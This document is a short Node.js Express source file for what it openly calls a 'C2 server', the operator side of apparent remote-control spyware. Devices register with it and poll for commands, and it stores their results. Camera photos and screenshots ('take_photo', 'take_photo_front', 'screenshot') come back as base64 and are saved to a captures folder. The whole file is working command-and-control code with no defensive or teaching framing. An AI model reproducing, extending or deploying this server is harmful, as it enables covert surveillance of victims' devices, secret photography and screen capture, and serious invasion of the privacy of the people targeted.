const express = require("express");
const fs = require("fs");
const path = require("path");

const app = express();
app.use(express.json({limit: "50mb"}));

// Create directory to save captured images
const capturesDir = path.join(__dirname, "captures");
if(!fs.existsSync(capturesDir)) fs.mkdirSync(capturesDir);

let devices = [];
let commands = {};

app.post("/register", (req,res)=>{

    const device = req.body;

    const id = devices.length;

    device.id = id;

    devices.push(device);

    console.log("NEW DEVICE CONNECTED:", device);

    res.json({device_id:id});
});

app.get("/devices",(req,res)=>{
    res.json(devices);
});

app.post("/command",(req,res)=>{

    const {device_id, command} = req.body;

    commands[device_id] = command;

    console.log("COMMAND SET:", device_id, command);

    res.send("ok");
});

app.get("/command/:device_id",(req,res)=>{

    const id = req.params.device_id;

    const cmd = commands[id] || "none";

    commands[id] = null;

    res.json({command:cmd});
});

let results = {};

// Image commands that return base64
const IMAGE_COMMANDS = ["take_photo", "take_photo_front", "screenshot"];

app.post("/result",(req,res)=>{

    const {device_id, command, result} = req.body;

    if(!results[device_id]) results[device_id] = [];

    // If it's an image command and result is base64, save to file
    if(IMAGE_COMMANDS.includes(command) && result && !result.startsWith("error")){
        const timestamp = Date.now();
        const filename = `${command}_device${device_id}_${timestamp}.jpg`;
        const filepath = path.join(capturesDir, filename);

        try {
            const buffer = Buffer.from(result, "base64");
            fs.writeFileSync(filepath, buffer);
            console.log(`IMAGE SAVED: ${filepath} (${buffer.length} bytes)`);

            results[device_id].push({
                command,
                result: `saved: ${filename}`,
                timestamp: new Date().toISOString()
            });
        } catch(e) {
            console.log(`IMAGE SAVE ERROR: ${e.message}`);
            results[device_id].push({command, result: `save_error: ${e.message}`, timestamp: new Date().toISOString()});
        }
    } else {
        results[device_id].push({command, result, timestamp: new Date().toISOString()});
        console.log(`RESULT FROM ${device_id}:`, command, "->", result.substring(0, 200));
    }

    res.send("ok");
});

app.get("/results/:device_id",(req,res)=>{

    const id = req.params.device_id;

    const deviceResults = results[id] || [];

    res.json(deviceResults);
});

app.listen(8080,()=>{
    console.log("C2 server running on port 8080");
    console.log(`Captures will be saved to: ${capturesDir}`);
});
